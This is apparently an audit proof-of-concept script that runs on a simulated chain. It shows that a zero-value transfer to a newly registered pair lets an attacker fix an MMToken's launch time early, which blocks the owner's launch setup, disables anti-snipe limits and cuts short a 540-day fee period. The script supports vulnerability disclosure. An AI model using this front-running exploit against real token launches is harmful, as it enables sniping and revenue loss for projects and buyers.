"""
Reachability robustness for FINDING 1: the seizure window exists in BOTH
plausible deployment orders, and it also permanently truncates the 540-day
slippage-tax period.
"""
import os, sys
sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))
from poc import *

DAY = 86400
E18 = 10**18


def base():
    c = Chain()
    mm = c.deploy('MMToken', ('string', 'string', 'address', 'address'), ('MM', 'MM', NFT, OPS))
    pair = c.deploy('MockPair')
    return c, mm, pair


print("=" * 78)
print("ORDER A (the flow the contract documents): setPair -> ... -> add liquidity")
print("=" * 78)
c, mm, pair = base()
c.call(OWNER, mm, 'setPair(address,bool)', ('address', 'bool'), (pair, True))
print("  owner: setPair(pair, true)                       [tx 1]")
c.warp(60)  # owner still has setTiers / whitelisting / feed wiring to do
ok, _ = c.try_call(ATTACKER, mm, 'transfer(address,uint256)', ('address', 'uint256'), (pair, 0))
(lt,) = c.call(OWNER, mm, 'launchTime()', ret_types=('uint256',))
print(f"  ATTACKER: transfer(pair, 0) ok={ok} -> launchTime={lt}   <-- SEIZED")
ok, err = c.try_call(OWNER, mm, 'setLaunchTime(uint256)', ('uint256',), (c.ts + DAY,))
print(f"  owner: setLaunchTime(...) ok={ok} revert={decode_err(err)}")

print()
print("=" * 78)
print("ORDER B (liquidity first, then register): add liquidity -> setPair -> setLaunchTime")
print("=" * 78)
c, mm, pair = base()
c.call(OWNER, mm, 'transfer(address,uint256)', ('address', 'uint256'), (pair, 10_000_000 * E18))
(lt,) = c.call(OWNER, mm, 'launchTime()', ret_types=('uint256',))
print(f"  owner: add liquidity BEFORE registering       -> launchTime={lt} (no stamp: isPair false)")
c.call(OWNER, mm, 'setPair(address,bool)', ('address', 'bool'), (pair, True))
print("  owner: setPair(pair, true)                       [tx 2]")
(launched,) = c.call(OWNER, mm, 'launched()', ret_types=('bool',))
print(f"  launched()={launched}  -> owner MUST still call setLaunchTime, so a gap is unavoidable")
c.warp(12)  # a single block on BSC (3s) is enough
ok, _ = c.try_call(ATTACKER, mm, 'transfer(address,uint256)', ('address', 'uint256'), (pair, 0))
(lt,) = c.call(OWNER, mm, 'launchTime()', ret_types=('uint256',))
print(f"  ATTACKER: transfer(pair, 0) ok={ok} -> launchTime={lt}   <-- SEIZED")
ok, err = c.try_call(OWNER, mm, 'setLaunchTime(uint256)', ('uint256',), (c.ts + 7 * DAY,))
print(f"  owner: setLaunchTime(now+7d) ok={ok} revert={decode_err(err)}")

print()
print("=" * 78)
print("Owner cannot repair the anti-snipe window AFTER the seizure")
print("=" * 78)
c, mm, pair = base()
c.call(OWNER, mm, 'setPair(address,bool)', ('address', 'bool'), (pair, True))
c.call(ATTACKER, mm, 'transfer(address,uint256)', ('address', 'uint256'), (pair, 0))  # seize
c.warp(30 * DAY)                                                                      # owner notices later
c.call(OWNER, mm, 'setTiers(uint256[],uint256[])', ('uint256[]', 'uint256[]'),
       ([7 * DAY], [1_000_000 * E18]))
(bra,) = c.call(OWNER, mm, 'buyRestrictionActive()', ret_types=('bool',))
print(f"  owner re-runs setTiers(7 days) 30 days after the seizure "
      f"-> buyRestrictionActive()={bra}")
c.call(OWNER, mm, 'setTiers(uint256[],uint256[])', ('uint256[]', 'uint256[]'),
       ([400 * DAY], [1_000_000 * E18]))
(bra,) = c.call(OWNER, mm, 'buyRestrictionActive()', ret_types=('bool',))
print(f"  only a 400-day window re-activates it -> buyRestrictionActive()={bra}")
print("  => the sole remedy is a restriction window that outlives the seizure gap,")
print("     which gates ALL buying for that whole period. No clean recovery exists.")

print()
print("=" * 78)
print("Side effect: the 540-day slippage-tax period is permanently truncated")
print("=" * 78)
c, mm, pair = base()
c.call(OWNER, mm, 'setPair(address,bool)', ('address', 'bool'), (pair, True))
c.call(ATTACKER, mm, 'transfer(address,uint256)', ('address', 'uint256'), (pair, 0))
seized_at = c.ts
c.warp(90 * DAY)   # real launch happens 90 days later
c.call(OWNER, mm, 'transfer(address,uint256)', ('address', 'uint256'), (pair, 10_000_000 * E18))
real_launch = c.ts
c.warp(450 * DAY)  # 450 days of real trading = 540 days after the seizure
(a,) = c.call(OWNER, mm, 'slippageFeeActive()', ret_types=('bool',))
print(f"  seizure t0, real launch t0+90d, now t0+540d -> slippageFeeActive()={a}")
print(f"  tax ran for {(c.ts - real_launch)//DAY} days of real trading instead of 540 "
      f"-> {540 - (c.ts - real_launch)//DAY} days of protocol revenue lost, unrecoverable")
